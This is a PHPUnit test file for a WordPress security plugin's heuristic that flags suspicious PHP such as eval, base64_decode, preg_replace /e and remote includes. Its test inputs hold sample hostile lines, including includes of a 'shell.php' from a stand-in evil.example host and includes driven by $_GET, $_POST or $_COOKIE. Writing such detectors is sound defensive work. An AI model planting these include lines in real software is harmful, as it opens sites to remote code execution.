<?php

declare(strict_types=1);

namespace BastionSecurityWP\Tests\Unit;

use BastionSecurityWP\Security\SuspiciousCodeHeuristic;
use PHPUnit\Framework\TestCase;

/**
 * The bounded suspicious-code heuristic: a pure pattern scan over the content
 * of a changed watched file. A hit is a signal to review a file, never a
 * verdict, and a clean scan never claims the file is safe.
 */
final class SuspiciousCodeHeuristicTest extends TestCase
{
    public function testTheHeuristicByteBoundIsFiveHundredTwentyFourKilobytes(): void
    {
        self::assertSame(524288, SuspiciousCodeHeuristic::HEURISTIC_BYTES);
    }

    public function testEmptyContentReportsNoSignal(): void
    {
        self::assertSame([], (new SuspiciousCodeHeuristic())->scan(''));
    }

    public function testEachFunctionCallPatternReportsItsSignalCodeCaseInsensitively(): void
    {
        $heuristic = new SuspiciousCodeHeuristic();

        foreach ([
            'eval' => ['eval($code);', 'EVAL ( $code );'],
            'base64_decode' => ['base64_decode($payload);', 'Base64_Decode($payload);'],
            'gzinflate' => ['gzinflate($blob);', 'GZINFLATE($blob);'],
            'assert' => ['assert($condition);', 'ASSERT($condition);'],
            'create_function' => ["create_function('\$a', 'return \$a;');", 'CREATE_FUNCTION($a, $b);'],
        ] as $code => $snippets) {
            foreach ($snippets as $snippet) {
                self::assertSame([$code], $heuristic->scan($snippet), $snippet . ' must report ' . $code . '.');
            }
        }
    }

    public function testNearMissCallsReportNothing(): void
    {
        $heuristic = new SuspiciousCodeHeuristic();

        foreach ([
            'evaluate($code);',
            'my_eval($code);',
            '$object->eval($code);',
            'base64_decode_strict($payload);',
            'gzinflate_init($blob);',
            'assertion($condition);',
            'my_create_function($a, $b);',
            'preg_replace_callback("/x/e", $callback, $subject);',
        ] as $snippet) {
            self::assertSame([], $heuristic->scan($snippet), $snippet . ' is not one of the watched calls.');
        }
    }

    public function testPregReplaceReportsOnlyWhenThePatternLiteralCarriesTheEvalModifier(): void
    {
        $heuristic = new SuspiciousCodeHeuristic();

        self::assertSame(['preg_replace_e'], $heuristic->scan("preg_replace('/a/e', 'b', \$subject);"));
        self::assertSame(['preg_replace_e'], $heuristic->scan('preg_replace("/a/ies", "b", $subject);'));
        self::assertSame(['preg_replace_e'], $heuristic->scan("PREG_REPLACE ( '#a#e' , 'b' , \$subject );"), 'A different delimiter carries the same /e modifier.');
        self::assertSame([], $heuristic->scan("preg_replace('/a/', 'b', \$subject);"), 'A plain preg_replace carries no /e modifier.');
        self::assertSame([], $heuristic->scan("preg_replace('/a/i', 'b', \$subject);"));
        self::assertSame([], $heuristic->scan('preg_replace($pattern, $replacement, $subject);'));
    }

    public function testRemoteIncludesReportOnlyWhenTheArgumentReferencesAUrlOrSuperglobal(): void
    {
        $heuristic = new SuspiciousCodeHeuristic();

        foreach ([
            "include 'http://evil.example/shell.php';",
            "require_once 'https://evil.example/shell.php';",
            'include("ftp://evil.example/shell.php");',
            "require 'data://text/plain;base64,PD9waHA=';",
            "include_once 'php://input';",
            "include \$_GET['template'];",
            'require_once($_POST["template"]);',
            "include \$_REQUEST['template'];",
            "require \$_COOKIE['template'];",
        ] as $snippet) {
            self::assertSame(['remote_include'], $heuristic->scan($snippet), $snippet . ' must report a remote include.');
        }

        foreach ([
            "include 'foo.php';",
            "require_once __DIR__ . '/x.php';",
            'include_once("templates/header.php");',
            "require 'partials/view.php';",
            "include get_include_path() . '/x.php';",
        ] as $snippet) {
            self::assertSame([], $heuristic->scan($snippet), $snippet . ' is a plain include.');
        }
    }

    public function testAnObfuscatedBlobNeedsThreeHundredAllowedCharactersInsideOneQuotedLiteral(): void
    {
        $heuristic = new SuspiciousCodeHeuristic();

        self::assertSame([], $heuristic->scan("<?php \$x = '" . str_repeat('A', 299) . "';"), 'A 299-character literal is below the threshold.');
        self::assertSame(['obfuscated_blob'], $heuristic->scan("<?php \$x = '" . str_repeat('A', 300) . "';"), 'A 300-character literal reaches the threshold.');
        self::assertSame(['obfuscated_blob'], $heuristic->scan('<?php $x = "' . str_repeat('A', 300) . '";'), 'A double-quoted base64 literal reaches the threshold.');
        self::assertSame([], $heuristic->scan("<?php \$x = '" . str_repeat('A', 299) . "!';"), 'A character outside the base64 alphabet disqualifies the literal.');
        self::assertSame([], $heuristic->scan('<?php // ' . str_repeat('A', 300)), 'An unquoted run is not a string literal.');
        self::assertSame(['obfuscated_blob'], $heuristic->scan("<?php \$x = '" . str_repeat('\\x41', 75) . "';"), 'Hex escapes are allowed in the literal.');
        self::assertSame([], $heuristic->scan("<?php \$x = '" . str_repeat('\\n', 150) . "';"), 'Other escape sequences are not a base64 or hex blob.');
    }

    public function testEveryPatternReportsSortedUniqueCodesFromTheClosedSet(): void
    {
        $content = implode("\n", [
            '<?php',
            'eval($a);',
            'base64_decode($b);',
            'gzinflate($c);',
            'assert($d);',
            "preg_replace('/x/e', 'y', \$e);",
            "create_function('\$f', 'return \$f;');",
            "include 'http://evil.example/shell.php';",
            "\$payload = '" . str_repeat('A', 320) . "';",
            'eval($a);',
        ]);

        self::assertSame([
            'assert',
            'base64_decode',
            'create_function',
            'eval',
            'gzinflate',
            'obfuscated_blob',
            'preg_replace_e',
            'remote_include',
        ], (new SuspiciousCodeHeuristic())->scan($content));
    }

    public function testArbitraryBytesNeverThrow(): void
    {
        $heuristic = new SuspiciousCodeHeuristic();

        self::assertSame([], $heuristic->scan("\x00\xff\xfe'"));
        self::assertSame([], $heuristic->scan(str_repeat("'", 4000)), 'Unmatched quotes are not a blob.');
    }
}
